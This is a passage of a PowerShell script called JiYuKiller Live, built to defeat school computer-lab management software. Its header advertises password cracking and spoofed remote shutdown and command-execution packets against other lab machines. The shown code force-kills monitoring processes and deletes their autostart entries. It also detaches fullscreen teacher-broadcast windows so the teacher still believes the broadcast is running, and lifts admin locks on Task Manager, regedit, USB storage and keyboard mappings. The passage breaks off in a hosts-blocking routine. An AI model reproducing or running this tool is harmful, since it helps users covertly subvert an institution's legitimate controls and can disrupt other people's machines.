<#
.SYNOPSIS
    JiYuKiller Live —— 无 exe、无需重启、S 模式下即可运行的机房工具箱（纯 PowerShell 版）

.DESCRIPTION
    学校机器开启 S 模式时，Windows 可能通过 WDAC/ConstrainedLanguage 同时限制 exe 与脚本能力。
    本脚本是纯 PowerShell 即时版，不做内核绕过：FullLanguage 下才能使用 WinForms、网络类型与指令；
    受限语言模式仅保留 cmdlet 级 env/defense/pwd，并明确返回代码 3。

    FullLanguage 下提供以下能力：

      1) 本机防御：杀极域/机房助手/传奇/联想进程、清自启动、全屏广播窗口化（含热键守护）
      2) 密码：机房小助手临时密码（5 个版本区间）、反解、极域卸载密码/Knock 口令
      3) 扫描：ARP 表 + 并发 ICMP，秒出在线机器并标教师机
      4) 极域指令：关机/重启/弹消息/远程运行（DMC 协议包，字段与主程序逐字节一致）；黑屏/恢复仅保留实验库接口，未经真机确认，不提供 GUI 按钮
      5) 环境体检：S 模式状态、还原卡迹象、管理员权限、能否绕过限制的可行性

.PARAMETER Action
    gui(默认) / env / defense / pwd / scan / shutdown / all

.EXAMPLE
    JiYuKiller-Live.bat                    # 打开图形界面
    JiYuKiller-Live.bat -Action all        # 命令行跑全套自检
    JiYuKiller-Live.bat -Action scan -Targets 192.168.1.1-254
    JiYuKiller-Live.bat -Action shutdown -TeacherIp 192.168.1.10 -Targets 192.168.1.101-120
    JiYuKiller-Live.bat -Action defense -DryRun

.NOTES
    作者：Rb9-1376    版本：3.7.1（与主程序同步；纯 PowerShell 能力范围见文章）
    仅用于你拥有管理权限的机房运维与教学测试环境。
#>
[CmdletBinding()]
param(
    [ValidateSet('menu', 'gui', 'env', 'defense', 'pwd', 'scan', 'shutdown', 'all')]
    [string]$Action = 'gui',

    [datetime]$Date = (Get-Date),
    [int]$Ascii = 0,

    [string]$TeacherIp = '',
    [string[]]$Targets = @(),
    [switch]$Reboot,
    [switch]$Spoof,

    [switch]$DryRun,
    [switch]$NoPInvoke,
    [switch]$LibraryOnly,
    [switch]$GuiProbe,
    [int]$Threads = 64,
    [int]$Timeout = 800,
    [int]$Countdown = 0,
    [string]$Wordlist = ''
)

$ErrorActionPreference = 'Continue'
$script:Version = '3.7.1'
$script:LogFile = $null
$script:PInvoke = $false
$script:Win32 = $null

# ══════════════════════════════════════════════════════════════════
#  输出
# ══════════════════════════════════════════════════════════════════
function Write-Out {
    param([string]$Text, [string]$Kind = 'info', [ConsoleColor]$Color = [ConsoleColor]::Gray)
    switch ($Kind) {
        'ok' { Write-Host "[OK]   $Text" -ForegroundColor Green }
        'warn' { Write-Host "[!]    $Text" -ForegroundColor Yellow }
        'err' { Write-Host "[X]    $Text" -ForegroundColor Red }
        'step' { Write-Host "[*]    $Text" -ForegroundColor Cyan }
        default { Write-Host "[i]    $Text" -ForegroundColor $Color }
    }
    if ($script:LogFile) {
        try { Add-Content -LiteralPath $script:LogFile -Value ("[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'), $Text) -Encoding UTF8 } catch { }
    }
}
function Write-Section([string]$Title) {
    Write-Host ''
    Write-Host ('=' * 62) -ForegroundColor DarkCyan
    Write-Host "  $Title" -ForegroundColor White
    Write-Host ('=' * 62) -ForegroundColor DarkCyan
}

# ══════════════════════════════════════════════════════════════════
#  环境
# ══════════════════════════════════════════════════════════════════
function Setup-Log {
    $dir = Join-Path $env:ProgramData 'JiYuKiller\logs'
    if (-not (Test-Path -LiteralPath $dir)) {
        try { New-Item -ItemType Directory -Path $dir -Force -ErrorAction Stop | Out-Null } catch { $dir = $env:TEMP }
    }
    try {
        $script:LogFile = Join-Path $dir ('live-{0}.log' -f (Get-Date -Format 'yyyyMMdd-HHmmss'))
        [System.IO.File]::WriteAllText($script:LogFile, '', (New-Object System.Text.UTF8Encoding($true)))
    } catch { $script:LogFile = $null }
}

function Test-Admin {
    try {
        $id = [Security.Principal.WindowsIdentity]::GetCurrent()
        $pr = New-Object Security.Principal.WindowsPrincipal($id)
        return $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch { return $false }
}

function Get-SModeState {
    <# 返回 @{ State='Yes'|'No'|'Maybe'; Sku=$null; SiPolicy=$false; CiCount=0; Reasons=@() } #>
    $sku = $null
    try {
        $p = Get-ItemProperty -LiteralPath 'HKLM:\SYSTEM\CurrentControlSet\Control\CI\Policy' -Name SkuPolicyRequired -ErrorAction Stop
        $sku = [int]$p.SkuPolicyRequired
    } catch { }

    $ciDir = Join-Path $env:SystemRoot 'System32\CodeIntegrity'
    $si = Test-Path -LiteralPath (Join-Path $ciDir 'SiPolicy.p7b')
    $cip = Join-Path $ciDir 'CiPolicies\Active'
    $count = 0
    if (Test-Path -LiteralPath $cip) {
        try { $count = @(Get-ChildItem -LiteralPath $cip -Filter '*.cip' -ErrorAction SilentlyContinue).Count } catch { }
    }
    $reasons = @()
    if ($sku -eq 1) { $reasons += 'SkuPolicyRequired=1（系统声明必须执行 S 模式策略）' }
    if ($si) { $reasons += 'SiPolicy.p7b 在位（S 模式强制策略文件）' }
    try {
        $cap = (Get-ItemProperty -LiteralPath 'HKLM:\SYSTEM\CurrentControlSet\Control\ProductOptions' -Name ProductPolicy -ErrorAction SilentlyContinue)
        if ($cap) { } # 预留
    } catch { }

    $state = 'No'
    if ($sku -eq 1 -and $si) { $state = 'Yes' }
    elseif ($sku -eq 1 -or $si) { $state = 'Maybe' }

    return [pscustomobject]@{
        State    = $state
        Sku      = $sku
        SiPolicy = $si
        CiCount  = $count
        Reasons  = $reasons
        CiDir    = $ciDir
    }
}

function Get-RestoreCardSigns {
    <# 识别常见还原卡/冰点类软件（重启会吃掉一切改动） #>
    $hits = @()
    $keys = @(
        @{ Name = 'DFServ'; Label = '冰点还原 Deep Freeze' },
        @{ Name = 'FrzState'; Label = '冰点还原（状态驱动）' },
        @{ Name = 'DeepFreeze'; Label = '冰点还原' },
        @{ Name = 'HDDGURD'; Label = '硬盘保护卡 HDDGUARD' },
        @{ Name = 'Shadow Defender'; Label = 'Shadow Defender' },
        @{ Name = 'Returnil'; Label = 'Returnil 影子系统' },
        @{ Name = 'RedCard'; Label = '红卡还原' },
        @{ Name = 'BSE'; Label = 'BSE 还原' },
        @{ Name = 'WFBSSvrLogShow'; Label = '联想云教室' },
        @{ Name = 'RestoreCard'; Label = '还原卡' },
        @{ Name = 'LenovoRestore'; Label = '联想网络还原' },
        @{ Name = 'pnsvc'; Label = '盘古/网络还原' }
    )
    foreach ($k in $keys) {
        try {
            if (Get-Service -Name $k.Name -ErrorAction SilentlyContinue) { $hits += $k.Label }
        } catch { }
    }
    try {
        $svcRoot = 'HKLM:\SYSTEM\CurrentControlSet\Services'
        $pat = 'frz|freeze|gurd|shadow|returnil|redcard|restore|hdd|pnsvc|dss'
        foreach ($n in (Get-ChildItem -LiteralPath $svcRoot -ErrorAction SilentlyContinue | Select-Object -ExpandProperty PSChildName)) {
            if ($n -match $pat) {
                if ($hits -notcontains $n) { $hits += ('驱动/服务: ' + $n) }
            }
        }
    } catch { }
    return $hits
}

function Get-EnvReport {
    $adm = Test-Admin
    $sm = Get-SModeState
    # 不依赖 WMI（部分机房/沙箱里 WMI 被策略禁用），直接读注册表
    $os = '未知'
    try {
        $os = (Get-ItemProperty -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' -Name ProductName -ErrorAction Stop).ProductName
    } catch { }
    $build = try { [Environment]::OSVersion.Version.Build } catch { 0 }
    $psv = $PSVersionTable.PSVersion.ToString()
    $lm = try { $ExecutionContext.SessionState.LanguageMode.ToString() } catch { 'Unknown' }
    $cards = Get-RestoreCardSigns
    return [pscustomobject]@{
        Admin     = $adm
        SMode     = $sm.State
        Sku       = $sm.Sku
        SiPolicy  = $sm.SiPolicy
        CiCount   = $sm.CiCount
        CiDir     = $sm.CiDir
        Reasons   = $sm.Reasons
        OS        = $os
        Build     = $build
        PSVersion = $psv
        LangMode  = $lm
        Restore   = $cards
        Computer  = $env:COMPUTERNAME
    }
}

function Show-EnvReport {
    $r = Get-EnvReport
    Write-Section 'JiYuKiller Live —— 环境体检'
    Write-Host ("  {0,-16}: {1}" -f '脚本版本', $script:Version)
    Write-Host ("  {0,-16}: {1} / {2}" -f 'PowerShell', $r.PSVersion, $r.LangMode)
    Write-Host ("  {0,-16}: {1}" -f '计算机', $r.Computer)
    Write-Host ("  {0,-16}: {1} (build {2})" -f '系统', $r.OS, $r.Build)
    if ($r.Admin) { Write-Host ("  {0,-16}: 是" -f '管理员权限') -ForegroundColor Green }
    else { Write-Host ("  {0,-16}: 否（部分功能会失败，建议右键用管理员运行）" -f '管理员权限') -ForegroundColor Yellow }
    Write-Host ("  {0,-16}: {1}" -f 'S 模式判定', $r.SMode) -ForegroundColor $(if ($r.SMode -eq 'Yes') { 'Yellow' } else { 'Green' })
    Write-Host ("  {0,-16}: {1}" -f 'SkuPolicyRequired', $r.Sku)
    Write-Host ("  {0,-16}: {1}" -f 'SiPolicy.p7b', $r.SiPolicy)
    Write-Host ("  {0,-16}: {1} 个" -f 'CiPolicies\Active', $r.CiCount)
    if ($r.Reasons.Count -gt 0) { foreach ($x in $r.Reasons) { Write-Host "                     - $x" -ForegroundColor DarkYellow } }
    if ($r.Restore.Count -gt 0) {
        Write-Host ("  {0,-16}: {1}" -f '还原/冰点迹象', ($r.Restore -join '、')) -ForegroundColor Yellow
        Write-Host '                     注意：还原卡会在重启后撤销所有系统改动（含 S 模式策略改动）'
    } else {
        Write-Host ("  {0,-16}: 未发现" -f '还原/冰点迹象') -ForegroundColor Green
    }
    Write-Host ''
    if ($r.SMode -eq 'Yes') {
        Write-Host '  → 这台机器处于 S 模式：exe 装不上也跑不了。' -ForegroundColor Yellow
        Write-Host '    本脚本不落地 exe，可继续使用：-Action defense / pwd / scan / shutdown' -ForegroundColor Yellow
        Write-Host '    想彻底解除 S 模式请看：ExitSMode-AndRun.bat（需重启，还原卡需先解除）' -ForegroundColor DarkGray
    } else {
        Write-Host '  → 本机不在 S 模式，第三方程序可以正常执行。' -ForegroundColor Green
    }
    return $r
}

# ══════════════════════════════════════════════════════════════════
#  P/Invoke（Add-Type 内存编译；S 模式下 csc.exe 属系统组件，可用）
# ══════════════════════════════════════════════════════════════════
function Initialize-PInvoke {
    if ($script:PInvoke) { return $true }
    if ($NoPInvoke) { Write-Out '已指定 -NoPInvoke：窗口化/热键功能不可用' warn; return $false }
    $cs = @'
using System;
using System.Text;
using System.Collections.Generic;
using System.Runtime.InteropServices;
public class JykWin32 {
    public delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);
    [DllImport("user32.dll")] public static extern bool EnumWindows(EnumWindowsProc cb, IntPtr p);
    [DllImport("user32.dll")] public static extern bool IsWindowVisible(IntPtr h);
    [DllImport("user32.dll")] public static extern int GetWindowTextLength(IntPtr h);
    [DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetWindowText(IntPtr h, StringBuilder s, int n);
    [DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetClassName(IntPtr h, StringBuilder s, int n);
    [DllImport("user32.dll")] public static extern bool GetWindowRect(IntPtr h, out RECT r);
    [DllImport("user32.dll")] public static extern int GetWindowLong(IntPtr h, int i);
    [DllImport("user32.dll")] public static extern int SetWindowLong(IntPtr h, int i, int v);
    [DllImport("user32.dll")] public static extern bool SetWindowPos(IntPtr h, IntPtr after, int x, int y, int cx, int cy, uint flags);
    [DllImport("user32.dll")] public static extern uint GetWindowThreadProcessId(IntPtr h, out uint pid);
    [StructLayout(LayoutKind.Sequential)] public struct RECT { public int Left, Top, Right, Bottom; }
    public const int GWL_STYLE = -16, GWL_EXSTYLE = -20;
    public const int WS_POPUP = unchecked((int)0x80000000);
    public const int WS_OVERLAPPEDWINDOW = 0x00CF0000;
    public const uint SWP_FRAMECHANGED = 0x0020, SWP_SHOWWINDOW = 0x0040, SWP_NOZORDER = 0x0004;

    public static List<IntPtr> FullScreenWindows() {
        var list = new List<IntPtr>();
        EnumWindows(delegate(IntPtr h, IntPtr p) {
            if (!IsWindowVisible(h)) return true;
            var r = new RECT();
            if (!GetWindowRect(h, out r)) return true;
            int w = r.Right - r.Left, ht = r.Bottom - r.Top;
            if (w < 640 || ht < 480) return true;
            int sx = GetSystemMetrics(0), sy = GetSystemMetrics(1);
            if (r.Left <= 0 && r.Top <= 0 && w >= sx - 4 && ht >= sy - 4) list.Add(h);
            return true;
        }, IntPtr.Zero);
        return list;
    }
    [DllImport("user32.dll")] public static extern int GetSystemMetrics(int i);
    public static string TitleOf(IntPtr h) { var sb = new StringBuilder(512); GetWindowText(h, sb, 512); return sb.ToString(); }
    public static string ClassOf(IntPtr h) { var sb = new StringBuilder(256); GetClassName(h, sb, 256); return sb.ToString(); }
    public static uint PidOf(IntPtr h) { uint pid; GetWindowThreadProcessId(h, out pid); return pid; }
    public static string[] ProcNamesOf(List<IntPtr> hs) {
        var arr = new string[hs.Count];
        for (int i = 0; i < hs.Count; i++) { try { arr[i] = System.Diagnostics.Process.GetProcessById((int)PidOf(hs[i])).ProcessName; } catch { arr[i] = "?"; } }
        return arr;
    }
    [DllImport("user32.dll")] public static extern IntPtr SetParent(IntPtr h, IntPtr parent);
    [DllImport("user32.dll")] public static extern IntPtr GetParent(IntPtr h);
    [DllImport("user32.dll")] public static extern bool MoveWindow(IntPtr h, int x, int y, int w, int ht, bool repaint);
    public const int WS_CHILD = 0x40000000, WS_VISIBLE = 0x10000000;

    // 容器式窗口化（与主程序 BroadcastWindow 同一套做法）：
    // 原窗口改 WS_CHILD 并挂进我们自己建的容器窗口，不再由窗口管理器当顶层窗口管理。
    public static bool AttachTo(IntPtr view, IntPtr container, int w, int ht) {
        int style = GetWindowLong(view, GWL_STYLE);
        style = (style & ~WS_POPUP) | WS_CHILD | WS_VISIBLE;
        SetWindowLong(view, GWL_STYLE, style);
        SetParent(view, container);
        MoveWindow(view, 0, 0, w, ht, true);
        SetWindowPos(view, IntPtr.Zero, 0, 0, w, ht, SWP_FRAMECHANGED | SWP_SHOWWINDOW);
        return GetParent(view) == container;
    }

    public static void Detach(IntPtr view, int w, int ht) {
        SetParent(view, IntPtr.Zero);
        int style = GetWindowLong(view, GWL_STYLE);
        style = (style & ~WS_CHILD) | WS_POPUP | WS_VISIBLE;
        SetWindowLong(view, GWL_STYLE, style);
        SetWindowPos(view, IntPtr.Zero, 80, 80, w, ht, SWP_FRAMECHANGED | SWP_SHOWWINDOW);
    }

    public static int Windowize(IntPtr h) {
        int style = GetWindowLong(h, GWL_STYLE);
        int ex = GetWindowLong(h, GWL_EXSTYLE);
        style = (style & ~WS_POPUP) | WS_OVERLAPPEDWINDOW;
        SetWindowLong(h, GWL_STYLE, style);
        SetWindowLong(h, GWL_EXSTYLE, ex & ~WS_POPUP);
        SetWindowPos(h, IntPtr.Zero, 80, 80, 960, 600, SWP_FRAMECHANGED | SWP_SHOWWINDOW | SWP_NOZORDER);
        return style;
    }
}
'@
    try {
        Add-Type -TypeDefinition $cs -Language CSharp -ErrorAction Stop
        $script:Win32 = [JykWin32]
        $script:PInvoke = $true
        return $true
    } catch {
        Write-Out ('Add-Type 失败（窗口化/热键不可用）：' + $_.Exception.Message) warn
        return $false
    }
}

# ══════════════════════════════════════════════════════════════════
#  本机防御
# ══════════════════════════════════════════════════════════════════
function Get-TargetCatalog {
    [pscustomobject]@{
        JiYu      = @('StudentMain', 'TeacherMain', 'EcnSvc', 'GATESRV', 'MasterHelper', 'ProcHelper', 'Shutdown', 'TDChalk', 'TDNetFilter', 'TopDomain')
        Assistant = @('jfglz', 'jfglzsn', 'jfglzsp', 'proz', 'prozs', 'przs', 'jcctzxl', 'jcctzx', 'udwchk', 'zmserv', 'jfglzs')
        Legend    = @('Student', 'PsGhost', 'secprocess', 'SECService', 'MirrorProInfo', 'ClickShow', 'GtSRun')
        Lenovo    = @('WFBSMon', 'WFBSMlogon', 'WFBSSvrLogShow', 'SCLTK', 'lenovoLockScreen', 'PortControl64', 'DesktopCheck', 'DeploymentAgent', 'DeploymentManager', 'ResetIp', 'tvnserver32')
        Autostart = @('jfglzs', 'jfglzsn', 'jfglzsp', 'prozs', 'przs', 'jcctzxl', 'jcctzx', 'udwchk', 'zmserv', 'StudentMain', 'GATESRV')
    }
}

function Get-TargetProcesses {
    $cat = Get-TargetCatalog
    $map = @{}
    foreach ($n in $cat.JiYu) { $map[$n.ToLower()] = '极域' }
    foreach ($n in $cat.Assistant) { if (-not $map.ContainsKey($n.ToLower())) { $map[$n.ToLower()] = '机房助手' } }
    foreach ($n in $cat.Legend) { if (-not $map.ContainsKey($n.ToLower())) { $map[$n.ToLower()] = '传奇' } }
    foreach ($n in $cat.Lenovo) { if (-not $map.ContainsKey($n.ToLower())) { $map[$n.ToLower()] = '联想' } }

    $result = @()
    foreach ($p in (Get-Process -ErrorAction SilentlyContinue)) {
        $ln = $p.ProcessName.ToLower()
        $path = ''
        try { $path = $p.Path } catch { }
        $kind = $null
        if ($map.ContainsKey($ln)) { $kind = $map[$ln] }
        elseif ($ln -eq 'about') {
            $title = ''
            try { $title = $p.MainWindowTitle } catch { }
            if (Test-JykAssistantIdentity -Name $ln -Path $path -Title $title) { $kind = '机房助手' }
        }
        if ($kind) {
            $result += [pscustomobject]@{
                Name    = $p.ProcessName
                Id      = $p.Id
                Kind    = $kind
                Path    = $path
                Started = (try { $p.StartTime.ToString('HH:mm:ss') } catch { '-' })
            }
        }
    }
    return $result
}

function Invoke-KillTargets {
    param([string[]]$Only = @(), [switch]$Quiet)
    $list = Get-TargetProcesses
    if ($Only.Count -gt 0) { $list = $list | Where-Object { $Only -contains $_.Name } }
    if (-not $list -or $list.Count -eq 0) { if (-not $Quiet) { Write-Out '没有发现目标进程' } ; return 0 }
    $killed = 0
    foreach ($t in $list) {
        if ($DryRun) { Write-Out ("[DryRun] 将结束 {0} (PID {1}, {2})" -f $t.Name, $t.Id, $t.Kind); continue }
        try {
            Stop-Process -Id $t.Id -Force -ErrorAction Stop
            $killed++
            if (-not $Quiet) { Write-Out ("已结束 {0} (PID {1}, {2})" -f $t.Name, $t.Id, $t.Kind) ok }
        } catch {
            if (-not $Quiet) { Write-Out ("结束 {0} 失败（受保护进程，需管理员/安全模式）：{1}" -f $t.Name, $_.Exception.Message) warn }
        }
    }
    return $killed
}

function Get-RegModel {
    # 测试/演练专用的"假注册表"：设置 $env:JYK_LIVE_REGJSON 后，自启动项读写都作用于这个 JSON，
    # 完全不碰真实注册表（沙箱、只读机房、演示环境都能验证同一套匹配/备份/还原逻辑）。
    if (-not $env:JYK_LIVE_REGJSON) { return $null }
    $model = @{}
    if (-not (Test-Path -LiteralPath $env:JYK_LIVE_REGJSON)) { return $model }
    try {
        $raw = Get-Content -LiteralPath $env:JYK_LIVE_REGJSON -Raw -Encoding UTF8
        if ($raw) {
            $o = $raw | ConvertFrom-Json
            foreach ($p in $o.PSObject.Properties) {
                $vals = @{}
                foreach ($q in $p.Value.PSObject.Properties) { $vals[$q.Name] = "$($q.Value)" }
                $model[$p.Name] = $vals
            }
        }
    } catch { }
    return $model
}

function Save-RegModel($Model) {
    if (-not $env:JYK_LIVE_REGJSON) { return }
    $o = [ordered]@{}
    foreach ($k in $Model.Keys) {
        $v = [ordered]@{}
        foreach ($n in $Model[$k].Keys) { $v[$n] = $Model[$k][$n] }
        $o[$k] = $v
    }
    try { $o | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $env:JYK_LIVE_REGJSON -Encoding UTF8 } catch { }
}

function Clear-TargetAutostart {
    param([switch]$Restore)
    $cat = Get-TargetCatalog
    $backupDir = if ($env:JYK_LIVE_BACKUP) { $env:JYK_LIVE_BACKUP } else { Join-Path $env:ProgramData 'JiYuKiller\live-backup' }
    $backupFile = Join-Path $backupDir 'autostart.json'
    $hives = @('HKCU:\Software\Microsoft\Windows\CurrentVersion\Run', 'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run', 'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run')
    $changed = 0
    $model = Get-RegModel

    if ($Restore) {
        if (-not (Test-Path -LiteralPath $backupFile)) { Write-Out '没有备份文件，无法还原' warn; return 0 }
        $items = Get-Content -LiteralPath $backupFile -Raw -Encoding UTF8 | ConvertFrom-Json
        foreach ($it in $items) {
            try {
                if ($null -ne $model) {
                    if (-not $model.ContainsKey($it.Hive)) { $model[$it.Hive] = @{} }
                    $model[$it.Hive][$it.Name] = "$($it.Value)"
                    $changed++
                    Write-Out ("已还原 {0} → {1}" -f $it.Name, $it.Hive) ok
                    continue
                }
                if (-not (Test-Path -LiteralPath $it.Hive)) { New-Item -Path $it.Hive -Force | Out-Null }
                Set-ItemProperty -LiteralPath $it.Hive -Name $it.Name -Value $it.Value -ErrorAction Stop
                $changed++
                Write-Out ("已还原 {0} → {1}" -f $it.Name, $it.Hive) ok
            } catch { Write-Out ("还原 {0} 失败：{1}" -f $it.Name, $_.Exception.Message) warn }
        }
        if ($null -ne $model -and $changed -gt 0) { Save-RegModel $model }
        return $changed
    }

    $saved = @()

    if ($null -ne $model) {
        foreach ($h in @($model.Keys)) {
            $vals = $model[$h]
            if ($null -eq $vals) { continue }
            foreach ($n in @($vals.Keys)) {
                $val = "$($vals[$n])"
                $match = $false
                foreach ($a in $cat.Autostart) { if ($n -like "*$a*" -or $val -like "*$a*") { $match = $true; break } }
                if (-not $match) { continue }
                $saved += [pscustomobject]@{ Hive = $h; Name = $n; Value = $val }
                if ($DryRun) { Write-Out ("[DryRun] 将删除自启动 {0} @ {1}" -f $n, $h); continue }
                $vals.Remove($n)
                $changed++
                Write-Out ("已删除自启动 {0} @ {1}" -f $n, $h) ok
            }
        }
        if ($changed -gt 0 -and -not $DryRun) { Save-RegModel $model }
    } else {
        foreach ($h in $hives) {
            if (-not (Test-Path -LiteralPath $h)) { continue }
            try { $props = Get-ItemProperty -LiteralPath $h -ErrorAction Stop } catch { continue }
            foreach ($p in $props.PSObject.Properties) {
                if ($p.Name -like 'PS*') { continue }
                $match = $false
                foreach ($a in $cat.Autostart) { if ($p.Name -like "*$a*" -or ("$($p.Value)" -like "*$a*")) { $match = $true; break } }
                if (-not $match) { continue }
                $saved += [pscustomobject]@{ Hive = $h; Name = $p.Name; Value = "$($p.Value)" }
                if ($DryRun) { Write-Out ("[DryRun] 将删除自启动 {0} @ {1}" -f $p.Name, $h); continue }
                try {
                    Remove-ItemProperty -LiteralPath $h -Name $p.Name -ErrorAction Stop
                    $changed++
                    Write-Out ("已删除自启动 {0} @ {1}" -f $p.Name, $h) ok
                } catch { Write-Out ("删除自启动 {0} 失败：{1}" -f $p.Name, $_.Exception.Message) warn }
            }
        }
    }

    if ($saved.Count -gt 0 -and -not $DryRun) {
        try {
            if (-not (Test-Path -LiteralPath $backupDir)) { New-Item -ItemType Directory -Path $backupDir -Force | Out-Null }
            $saved | ConvertTo-Json -Depth 3 | Set-Content -LiteralPath $backupFile -Encoding UTF8
            Write-Out ('自启动项已备份：' + $backupFile) ok
        } catch { Write-Out ('备份自启动失败：' + $_.Exception.Message) warn }
    }
    return $changed
}

function Get-BroadcastWindows {
    if (-not (Initialize-PInvoke)) { return @() }
    $hs = [JykWin32]::FullScreenWindows()
    $names = [JykWin32]::ProcNamesOf($hs)
    $out = @()
    for ($i = 0; $i -lt $hs.Count; $i++) {
        $out += [pscustomobject]@{
            Handle = $hs[$i]
            Proc   = $names[$i]
            Title  = [JykWin32]::TitleOf($hs[$i])
            Class  = [JykWin32]::ClassOf($hs[$i])
        }
    }
    return $out
}

function Invoke-WindowizeAll {
    param([switch]$Restore)
    if ($DryRun) { Write-Out '[DryRun] 将遍历全屏窗口并改样式' ; return 0 }
    if (-not (Initialize-PInvoke)) { return 0 }
    $hs = [JykWin32]::FullScreenWindows()
    if ($hs.Count -eq 0) { Write-Out '当前没有全屏窗口' ; return 0 }
    foreach ($h in $hs) { [void][JykWin32]::Windowize($h) }
    Write-Out ("已把 {0} 个全屏窗口改成可移动窗口" -f $hs.Count) ok
    return $hs.Count
}

# ── v3.2：容器式窗口化（主程序 BroadcastWindow 同款思路，效果更稳） ──
$script:Wrapped = @{}

function Invoke-WindowizeContainer {
    <# 把全屏广播窗口挂进自建容器窗口：可拖动、可缩放，教师端仍认为在广播 #>
    param([switch]$Restore)

    if (-not (Initialize-PInvoke)) { return 0 }

    if ($Restore) {
        $n = 0
        foreach ($k in @($script:Wrapped.Keys)) {
            $it = $script:Wrapped[$k]
            try { [void][JykWin32]::Detach([IntPtr]$k, 960, 600) } catch { }
            try { $it.Form.Close(); $it.Form.Dispose() } catch { }
            $script:Wrapped.Remove($k)
            $n++
        }
        Write-Out ("已还原 {0} 个窗口" -f $n) ok
        return $n
    }

    if ($DryRun) { Write-Out '[DryRun] 将把全屏窗口挂进容器' ; return 0 }

    try { Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop }
    catch { Write-Out ('容器式窗口化需要 WinForms（' + $_.Exception.Message + '），改用普通样式修改') warn; return (Invoke-WindowizeAll) }

    $selfPid = $PID
    $hs = [JykWin32]::FullScreenWindows()
    $n = 0
    foreach ($h in $hs) {
        if ($script:Wrapped.ContainsKey($h)) { continue }
        try { if ([JykWin32]::PidOf($h) -eq $selfPid) { continue } } catch { }
        $title = [JykWin32]::TitleOf($h)
        $f = New-Object System.Windows.Forms.Form
        $f.Text = ('屏幕广播（已窗口化）— ' + $(if ($title) { $title } else { '极域广播' }))
        $f.Size = New-Object System.Drawing.Size(960, 600)
        $f.StartPosition = 'Manual'
        $f.Left = 80; $f.Top = 80
        $f.MinimumSize = New-Object System.Drawing.Size(320, 240)
        [void]$f.Handle
        $view = $h
        $f.add_Resize({
                try {
                    $c = $this.ClientSize
                    [void][JykWin32]::MoveWindow($view, 0, 0, $c.Width, $c.Height, $true)
                } catch { }
            })
        $f.add_FormClosing({
                try { [void][JykWin32]::Detach($view, 960, 600) } catch { }
            })
        $ok = $false
        try { $ok = [JykWin32]::AttachTo($h, $f.Handle, 960, 600) } catch { $ok = $false }
        if (-not $ok) { try { $f.Dispose() } catch { }; continue }
        $f.Show()
        $script:Wrapped[$h] = [pscustomobject]@{ Form = $f; View = $h }
        $n++
    }
    if ($n -eq 0) { Write-Out '当前没有可挂进容器的全屏窗口' }
    else { Write-Out ("已容器式窗口化 {0} 个窗口（可在「本机防御」页点「还原容器窗口」撤回）" -f $n) ok }
    return $n
}

function Clear-ToolLocks {
    <# v3.2：解开常见「机房锁」——禁用 regedit/taskmgr/cmd、NoViewContextMenu、USB 存储、Win 键等 #>
    $changed = 0
    $sets = @(
        @{ Path = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System'; Name = 'DisableRegistryTools'; Value = 0 },
        @{ Path = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System'; Name = 'DisableTaskMgr'; Value = 0 },
        @{ Path = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer'; Name = 'NoViewContextMenu'; Value = 0 },
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'; Name = 'DisableRegistryTools'; Value = 0 },
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'; Name = 'DisableTaskMgr'; Value = 0 }
    )
    foreach ($s in $sets) {
        if (-not (Test-Path -LiteralPath $s.Path)) { continue }
        try {
            $cur = (Get-ItemProperty -LiteralPath $s.Path -Name $s.Name -ErrorAction Stop).$($s.Name)
            if ($cur -ne $s.Value) {
                if ($DryRun) { Write-Out ('[DryRun] 将把 ' + $s.Path + ' 的 ' + $s.Name + ' 改为 ' + $s.Value) }
                else { Set-ItemProperty -LiteralPath $s.Path -Name $s.Name -Value $s.Value -Force -ErrorAction Stop; $changed++ }
            }
        } catch { }
    }
    # USB 存储
    $usb = 'HKLM:\SYSTEM\CurrentControlSet\Services\USBSTOR'
    try {
        if (Test-Path -LiteralPath $usb) {
            $start = (Get-ItemProperty -LiteralPath $usb -Name Start -ErrorAction Stop).Start
            if ($start -ne 3) {
                if ($DryRun) { Write-Out '[DryRun] 将把 USBSTOR 的 Start 改为 3' }
                else { Set-ItemProperty -LiteralPath $usb -Name Start -Value 3 -Force -ErrorAction Stop; $changed++ }
            }
        }
    } catch { }
    # 扫描码映射（常见键位屏蔽）
    foreach ($k in @('HKLM:\SYSTEM\CurrentControlSet\Control\Keyboard Layout')) {
        try {
            $v = (Get-ItemProperty -LiteralPath $k -Name 'Scancode Map' -ErrorAction SilentlyContinue).'Scancode Map'
            if ($null -ne $v) {
                if ($DryRun) { Write-Out '[DryRun] 将删除 Scancode Map（键位屏蔽）' }
                else { Remove-ItemProperty -LiteralPath $k -Name 'Scancode Map' -Force -ErrorAction Stop; $changed++ }
            }
        } catch { }
    }
    if ($changed -gt 0) { Write-Out ("已解开 {0} 处限制" -f $changed) ok }
    return $changed
}

function Set-HostsBlock {
    param([switch]$Restore)
    $hosts = Join-Path $env:SystemRoot 'System32\drivers\etc\hosts'
    $begin = '# ---- JiYuKiller-live block begin ----'
    $end = '# ---- JiYuKiller-live block end ----'
    $real = $hosts
    if ($env:JYK_HOSTS_OVERRIDE) { $real = $env:JYK_HOSTS_OVERRIDE }
    if (-not (Test-Path -LiteralPath $real)) { Write-Out ("找不到 hosts：$real") warn; return $false }
    $text = ''
    try { $text = [System.IO.File]::ReadAllText($real) } catch { Write-Out ('读取 hosts 失败：' + $_.Exception.Message) warn; return $false }

    if ($Restore) {
        $i1 = $text.IndexOf($begin)
        $i2 = $text.IndexOf($end)
